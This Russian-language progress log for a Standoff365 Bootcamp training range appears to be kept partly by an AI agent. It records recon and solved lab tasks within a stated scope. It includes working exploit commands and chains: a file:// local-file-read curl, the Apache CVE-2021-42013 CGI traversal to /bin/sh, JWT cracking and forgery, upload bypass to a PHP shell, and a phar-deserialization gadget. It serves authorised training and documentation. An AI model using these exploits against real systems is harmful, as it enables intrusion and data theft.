# Bootcamp Standoff365 — текущий прогресс

> Ведём по правилам `bootcamp/README.md`. Агент читает этот файл первым при старте сессии.
> **Секреты (пароли, токены, флаги) сюда НЕ пишем** — только в `.env` или в чат.

---

## Статус: ПОРОГ 300 ПРОЙДЕН — 6 ЗАДАЧ, РЕЙТИНГ 1191 (с ~2400)
**Дата:** 27.12.2026 (Вс, неделя 2 спринта). Обновлено по итогам сессии 27.12.

### Сводка спринта (Bootcamp Standoff365)
| Дата | Задачи | Баллы | Рейтинг |
|---|---|---|---|
| 26.12 | web-3-1 (SSRF utils), web-10 (CVE-2021-42013 calculator) | +100 | ~2400 |
| 27.12 | web-2-1 (LFI www), web-2-2 (LFI→RCE www), infra-1 (разведка), web-4 (upload→RCE shop) | +200 | **1191** |
| **Итого** | **6 задач** | **300** | порог пройден |

Позиция для портфолио: «Разведка → web (LFI/RCE/upload/SSRF/CVE) → документирование».
Следующая фаза — «Industry» (отработка только в окнах спринта, см. `_SPRINT/HANDOFF.md`).

### Полигон
| Параметр | Значение |
|---|---|
| Платформа | `https://hackbase.standoff365.com` (en-US / ru-RU) |
| Battle | `battle/7` = «Bootcamp», `status: in_progress`, `finishedAt: null` |
| **Scope (ТОЛЬКО ЭТО!)** | **`10.124.1.224/27`** (32 адреса) |
| Задач | **31** critical event (префиксы `[web]` / `[infra]`, есть подсказки) |
| Формат | single_player (redSolo), регистрация открыта |
| Сдача | **business risk** (`autoRisks: true`, `stepsRisks: true`), не «уязвимости» |
| Возвраты | `enableRevert: true`, лимит 3/сутки, интервал 60 мин |
| Простой | 05:00–09:00 UTC+3 (не работаем) |
| VPN-сервер | `93.186.49.156:443/tcp`, cipher AES-256-CBC |
| Гайд | `https://guide.cb.stf365.com/en/` |

### Что найдено 26.12 (подробно — в `01-recon/` и `02-web/`)

**Домен стенда:** `edu.stf` (DNS `bind.edu.stf` = 10.124.1.240).
**Ключевая ошибка конфигурации:** BIND отдаёт **AXFR всем** → полная карта домена
одной командой (18 записей, 12 хостов с сервисами). Документировано в
`01-recon/2026-12-26-recon-edu-stf.md`.

| Домен | IP | Что | Статус |
|---|---|---|---|
| `utils.edu.stf` | .237 | PDF converter (`convert.php`, mPDF 8.0.10) | ✅ **Local File Read** (без auth) |
| — (.232:8080) | .232 | Go-«симулятор АЭС» | ✅ **RCE от root** через загрузку «прошивки» |
| `calculator.edu.stf` | .232:80 | Apache 2.4.49 | ❌ CVE-2021-41773 не сработал (403/500) |
| `aircraft.edu.stf` | .231 | Bootstrap Login (JSESSIONID, Java) | — не разбирали |
| `library.edu.stf` | .233 | WordPress (Digital Crafts) | — |
| `wp.edu.stf` | .234 | WordPress + PHP 7.4.27 | — |
| `www.edu.stf` | .235 | Heavy Logistics + **vsftpd 3.0.3** | — |
| `gallery.edu.stf` | .236 | Apache 2.4.29, без title | — |
| `shop.edu.stf` | .238 | BCORE Admin Dashboard (магазин) | — |
| `tokenizer.edu.stf` | .239 | «Test auth Server» + **PostgreSQL 5432** | — |
| `smashmusic.edu.stf` | .241 | SmashMusic | — |
| `test-webserver.edu.stf` | .242 | «Offline» | — |
| `vpn.edu.stf` | .253:443 | TLS-сервис, не опознан | — |
| `bind.edu.stf` | .240:53 | BIND 9.16.48 | ✅ AXFR |
| `mail.edu.stf` | **.203** | ⛔ **ВНЕ SCOPE** — не трогаем | — |

### Задача 1 — `utils.edu.stf` (10.124.1.237): Local File Read
`POST /convert.php` (без аутентификации), поле `url` → `curl_init($_REQUEST['url'])`
без валидации схемы/адреса → `file://` читает файлы, содержимое уходит в PDF.

```bash
curl -s --resolve utils.edu.stf:80:10.124.1.237 -X POST \
  -F 'url=file:///etc/passwd' http://utils.edu.stf/convert.php -o p.pdf
pdftotext p.pdf -
```
Прочитано: `/etc/passwd`, `/var/www/html/convert.php` (**исходник**),
`composer.json` (mPDF 8.0.10), `nginx.conf`, `/etc/hosts`, **`/var/log/nginx/access.log`**.
Не прочитано (нет прав): `/etc/shadow`, `id_rsa`, `auth.log`.
HTTP-SSRF не работает (любой `http://` → 500 через 30 с).

### Задача 2 — Go-симулятор (10.124.1.232:8080): RCE от root
`temp=99999999999999999999` (переполнение; валидация `min/max` только в HTML) →
скрытая ветка «firmware update»: `GET /firmware` отдаёт **Go-бинарник симулятора**
(2.6 МБ, not stripped), форма грузит его на `POST /DNx4Vbb3bQbXstaUf9YkppEV`.

Реверс `main.main` (`go tool objdump`): zip `./firmware/update.zip` → запись
`Cxg6mbHM8UQXuCwefEDJS3QR` (содержимое = `SJazau2GzHT7vaD7XdMq7zwC`) + запись `sim.sh` →
`WriteFile("./firmware/sim.sh", ..., 0777)` → `exec.Command("./firmware/sim.sh", ...)` →
stdout в HTTP-ответ.

PoC: zip с маркером + своим `sim.sh` → `uid=0(root)`, `pwd=/backend`.
**Штатный `sim.sh` восстановлен из `firmware/firm.zip`**, сервис проверен — работает.
Флага в контейнере нет: задача про business risk, не про строку.

### Окружение
`nmap`, `ffuf`, `gobuster`, `feroxbuster`, `burpsuite`, `python3.14`, `curl`, `firefox`,
`go`, `objdump`, `pdftotext` — есть; `jq` — нет (парсим python3).
`sudo` требует пароль (агент его не имеет и не запрашивает).

### Следующий шаг (следующая сессия)
1. **Александр: сдать 2 находки на платформе** (business risk, структура — в
   `02-web/2026-12-26-...md`, разделы «Business risk»). Записать формат отчёта в `_notes/`.
2. `bash bootcamp/vpn-up.sh` → `vpn-status.sh`.
3. Следующая цель: `shop.edu.stf` (бизнес-логика) / `tokenizer.edu.stf` (auth + Postgres) /
   `www.edu.stf` (FTP 21 + логистика) / `aircraft.edu.stf` (Java-сессия).
4. `bash bootcamp/vpn-down.sh` → коммит.

### Жёсткие рамки
- Только `10.124.1.224/27`. Никаких сканов за пределами, никакой всей `10.124.x.x`.
  (`mail.edu.stf` = 10.124.1.203 — вне scope; мониторинг `10.159.3.25` и чужие
  VPN-адреса участников `10.127.x.x` — тоже не наши, только зафиксированы.)
- Никакого DoS/брутфорса/`nmap -T5` по подсети.
- Пароли/флаги — только `.env` или чат, никогда в git.
- Задача не пошла >1.5 ч → гипотезу в заметки, берём следующую (их 31).

### Журнал
| Время | Событие |
|---|---|
| 13:34 (23.12) | старт сессии, git чистый (`502cae7`) |
| 13:47 (23.12) | скрипты `vpn-up/status/down` созданы |
| 13:54 (23.12) | **VPN поднят**: `tun0 10.127.214.114/18`, маршруты `10.124.0.0/16` |
| 13:58 (23.12) | найдено: scope `10.124.1.224/27`, 31 задача, business risk |
| 14:18 (23.12) | VPN снят, QUICKSTART + конспект |
| 20:27 (26.12) | VPN поднят (Александр), маршруты проверены |
| 20:29 (26.12) | ping-sweep /27 → **14 хостов up** |
| 20:33 (26.12) | порт-скан top-100 → **21 сервис на 12 хостах** |
| 20:38 (26.12) | **AXFR с 10.124.1.240** → полная карта `edu.stf` (12 vhost'ов) |
| 20:45 (26.12) | `utils.edu.stf`: форма PDF-конвертера, поле `url` |
| 20:55 (26.12) | `url=file:///etc/passwd` → **200 + PDF с содержимым** (LFR) |
| 20:57 (26.12) | прочитан исходник `convert.php` (причина — 1 строка) |
| 21:09 (26.12) | `.232:8080`: переполнение `temp` → скрытая ветка firmware |
| 21:11 (26.12) | `/firmware` = Go-бинарник 2.6 МБ, реверс `main.main` |
| 21:22 (26.12) | zip с маркером + `sim.sh` → **RCE от root**, `uid=0(root)` |
| 21:29 (26.12) | штатный `sim.sh` восстановлен, сервис проверен — работает |
| 21:33 (26.12) | заметки в `01-recon/` и `02-web/`, летопись обновлена |

---

## 26.12.2026 (вечер) — 2 ЗАДАЧИ ЗАКРЫТЫ: 100 БАЛЛОВ

### Сдано
| Задача | Что это оказалось | Флаг | Баллы |
|---|---|---|---|
| [web-3-1] SSRF utils.edu.stf | `url=file://` / `url=http://127.0.0.1:9732` в `convert.php` | получен, засчитано | **+50** |
| [web-10] RCE calculator.edu.stf | **Apache 2.4.49 CVE-2021-42013** (CGI) на `.232:80` | получен, засчитано | **+50** |

**Итого: 100 баллов. Порог 300 ≈ ещё 4 задачи.**

### Формат сдачи (проверено на практике)
Форма — **одно поле для флага**, кнопка «Отправить отчёт». Никаких «описаний риска»
заполнять не нужно: `autoRisks` платформа подставляет сама.
Отправка → «засчитано» → +50 баллов. Лимит 3 отчёта/сутки, интервал 60 мин.
Записано: `_notes/2026-12-26-report-format.md`.

### Где брался флаг
**Текст задания прямо называет цель:**
- [web-3-1]: «обратитесь по внутреннему адресу на порт 9732 (`http://127.0.0.1:9732`)»;
- [web-10]: «выполните скрипт `/home/rceflag`».

Вывод: читать задание до конца — там указан внутренний адрес/порт/файл, который надо
достичь. Это и есть цель, а не «найди дыру вообще».

### [web-10] — как решено (важный урок)
Задача про **Apache 2.4.49 на порту 80**, а не про Go-симулятор.
Решающая деталь: **GET даёт 500, POST — 200**.

```bash
curl -s --path-as-is -X POST \
  'http://10.124.1.232/cgi-bin/.%2e/.%2e/.%2e/.%2e/.%2e/bin/sh' \
  -d 'echo Content-Type: text/plain; echo; id; /home/rceflag'
# -> uid=1(daemon) gid=1(daemon) groups=1(daemon)
# -> <FLAG web-10 — см. _SPRINT/.ai-out/flags.txt>
```
Причина: traversal выводит на `/bin/sh` как CGI-скрипт, а Apache запускает его только
на `POST` (тело уходит в stdin CGI). Первые `echo Content-Type: text/plain; echo;` —
чтобы ответ прошёл как валидный CGI-вывод.
`/home/rceflag` — **setuid root** бинарник (819 664 Б) в `/home` (рядом аккаунты
`cm, ptauditedu, ptopsedu, ptsudouseredu, ptuseredu` — заготовки под LPE-задачи).

### Побочная находка (не сдана, остаётся в запасе)
Go-«симулятор мощности АЭС» на `.232:8080`: загрузка «прошивки» без аутентификации →
`exec.Command("./firmware/sim.sh")` → **RCE от root** в отдельном контейнере
(`172.17.0.2`). Флага там нет (он на хосте). Кандидат на пункты
«Утечка конфиденциальной информации» / «Эксплуатация внутренних сервисов компании».
⚠️ Штатный `sim.sh` восстановлен из `firmware/firm.zip`, сервис работает.

### Обновлённые файлы
- `01-recon/tasks.md` — список 31 задачи + сопоставление с находками
- `02-web/2026-12-26-web10-apache-cve-2021-42013-rce.md` — решение [web-10]
- `02-web/2026-12-26-utils-edu-stf-lfr_and_simulator-rce.md` — [web-3-1] + симулятор
- `02-web/2026-12-26-platform-reports.md` — тексты отчётов (business risk)
- `_notes/2026-12-26-report-format.md` — формат сдачи

### Следующий шаг (обновлено 27.12 вечером)
Порог 300 пройден (рейтинг 1191). Приоритеты:
1. **Документирование** — writeup 27.12 (`02-web/2026-12-27-session-web21-22-infra1-web4.md`),
   обновление METRICS/HANDOFF/README: «Bootcamp: 300 баллов, 6 задач, топ-1191».
2. **Портфолио**: вплести Bootcamp-трек как «учебный полигон Standoff365»
   (6 задач, методички LFI/RCE/upload/SSRF/CVE) — в PITCH и METRICS.
   Industry-задачи — только в окнах спринта после перегона графика.
3. **Bootcamp** — поддерживать до перезапуска рейтинга: добить подсказанные
   цепочки ([web-2-3] LPE glibc CVE-2023-4911, [web-1-1] library, [web-5] SQLi
   tokenizer — гипотезы в writeup 27.12).
4. **Хвосты**: переписать git-историю (флаг в ddec7af) или приватизировать репо —
   требует подтверждения Александра.
5. **Не забыть**: очистить загруженный шелл `.238` (`assets/img/Profile_Uploaded/ptshell.php`)
   при следующем подъёме VPN (правило «восстановить стенд»).

### Журнал 27.12
| Время | Событие |
|---|---|
| ~07:30 | VPN поднят, контекст прочитан, git чистый (e387294) |
| ~08:30 | [web-2-1] LFI `/api/read.php?file=` на .235 → флаг `/etc/pt.flag` ✅ +50 |
| ~09:40 | [web-2-2] log poisoning vsftpd → `include()` → RCE на .235 ✅ +50 |
| ~10:20 | [infra-1] email из index.php (.235) → r_andrews@edu.stf ✅ +50 |
| ~10:45 | [web-5] tokenizer: token.php/check.php (JWT HS256) — тупик, секрет не найден |
| ~12:10 | [web-4] shop .238: EDB-50106, ExChangePicture.php upload → RCE → флаг ✅ +50 |
| ~13:00 | сдано 3 отчёта (лимит дня), web-4 принят утром 28.12 |
| итог | 300 баллов / 6 задач / рейтинг 1191 — порог пройден |

---

## 29.12.2026 (Вт) — [web-6] RCE smashmusic.edu.stf (.241)

**VPN:** поднят 13:40 (`tun0 10.127.214.114/18`), маршруты `10.124.0.0/16` ок.

**Задача:** [web-6] RCE на `smashmusic.edu.stf` (10.124.1.241) через Unrestricted File Upload.

**Ход:**
1. Разведка: лендинг «SmashMusic», JS `js/login_demo_userpanel.js` → `POST /core/demo_login.php`
   возвращает **JWT** (HS256), кладётся в cookie `jwt`, редирект `/userPanel.php`.
2. **Брутфорс JWT-секрета** (`hashcat -m 16500`, rockyou) → **`hetfield_`**.
3. **Фо́рж токена** `name=admin` тем же секретом → доступ к `/secret/secretPanel.php`
   и `/secret/uploadMusic.php` (в `/secret/` открыт **directory listing**).
4. **Обход фильтра загрузки**: Content-Type части → `audio/mpeg`; перебор расширений.
   Прошли `.phtml/.php5/.php3/.php7/.pht/.phar/.php.` → `uploads/<name>`.
   Apache исполняет `.phtml` и `.phar` как PHP → **RCE `uid=33(www-data)`**.
5. `?c=/home/rceflag` → **флаг получен** (SUID `rceflag`). Флаг — только в `.ai-out/flags-new.txt`.

**Итог:** [web-6] **засчитан, +50**. Накопленно: **9 задач / 450 очков** (9 x 50).

**Уборка:** залитые шеллы `uploads/s_*` → 404 (стенд откатился). Стенд чист.

**Артефакты (`.ai-out/`):** `jwt241.py`, `hc241.pot`, `forge241.py`,
`upload241.sh`, `upload241_bypass.sh`, `cleanup241.py`, `flags-new.txt`.
Writeup: `bootcamp/02-web/2026-12-29-session-web6-smashmusic-rce.md`.

**Отложено:** [web-1-1] library (.233) — порт 80 закрыт (только ssh), сервис лёг.

**Следующий шаг:** PortSwigger access control (2 лабы) + NOTES; 2 ответа в чатах (D3–D4).

---

## 01.01.2027 (Пт) — [web-8] RCE gallery.edu.stf (.236) — phar-десериализация

**VPN:** поднят 12:15 (`tun0 10.127.214.114/18`), маршруты `10.124.0.0/16` ок.

**Задача:** [web-8] RCE на `gallery.edu.stf` (10.124.1.236), низкая сложность, до 50 баллов.
Подсказки (3 шт.) прямо указали цепочку: `copy()` без фильтрации → чтение файлов;
`ImageSorting::__destruct` → `usort($ImageArr, $SortFunc)`; phar + `$SortFunc=system`.

**Ход:**
1. Разведка: `GET /` → форма загрузки картинок **файлом или по URL** (`ajax.php`, `action=uploadImage`);
   `action=getImageList` → JSON `[[file, mtime], ...]`. Apache 2.4.29 (Ubuntu 18.04).
2. **LFI через `copy()`**: `POST ajax.php action=uploadImage imageURL=file:///etc/passwd`
   → файл скопирован в `/images/946d1d5e...txt` и читается. Так же прочитаны
   `/var/www/html/ajax.php` и `/var/www/html/classes.php`.
3. **Точка десериализации — `md5_file($this->ImageUrl)`** в `UploadImageByURL::upload()`:
   для не-картинок путь идёт в `md5_file()`, а `phar://`-URL на файловой операции
   **десериализует метадату phar**.
4. **Гаджет — `ImageSorting::__destruct()`**: `usort($ImageArr, $SortFunc)`.
   При `$SortFunc = "system"` и `$ImageArr = [$cmd, $cmd]` выполняется команда
   (warning про `$result_code` by ref не мешает — проверено локально на PHP 8.4).
5. **Сборка phar** (`phar.readonly=0`): `setMetadata(new ImageSorting(ImageArr=[cmd,cmd], SortFunc="system"))`.
6. **Заливка** phar как `.txt` через `$_FILES` → `/images/f940c252bcd61626.txt`.
7. **Триггер:** `imageURL=phar:///var/www/html/images/f940c252bcd61626.txt`
   → RCE `uid=33(www-data)` → `/home/rceflag` (SUID root) → **флаг получен**.

**Итог:** [web-8] **засчитан, +50**. Накопленно: **10 задач / 500 очков**.

**Уборка:** залитые `.txt` удалены самоудаляющимся phar'ом (`find ... -newermt '2027-01-01' -delete`),
проверено: последний cleaner → **404**, `getImageList` в исходном виде (9 картинок). Стенд чист.

**Артефакты (`.ai-out/`):** `hints236.sh` / `hint236.txt`, `g236_s1.sh`, `g236_s2.sh`,
`g236_build_phar.php`, `g236_s3.sh`, `g236_test_usort.php`, `g236_cleanup*.sh`,
`flags-new.txt`. Writeup: `bootcamp/02-web/2027-01-01-session-web8-gallery-phar-rce.md`.

**Урок:** файловая операция (`md5_file`, `copy`, `file_exists`) над `phar://` — это десериализация,
даже если в коде слова «unserialize» нет. Ищем класс с `__destruct`/`__wakeup`, чьи свойства
попадают в опасный вызов (`usort`, `call_user_func`, `include`).

**Следующий шаг:** [web-9] wp .234 (Docker escape) или [web-7] .242 / [web-5] tokenizer .239;
затем PortSwigger access control (2 лабы) + 2 ответа в чатах; сверху — модуль №2 Портала
(регламент турнира 8 января) и сведение `TOOLS/`.
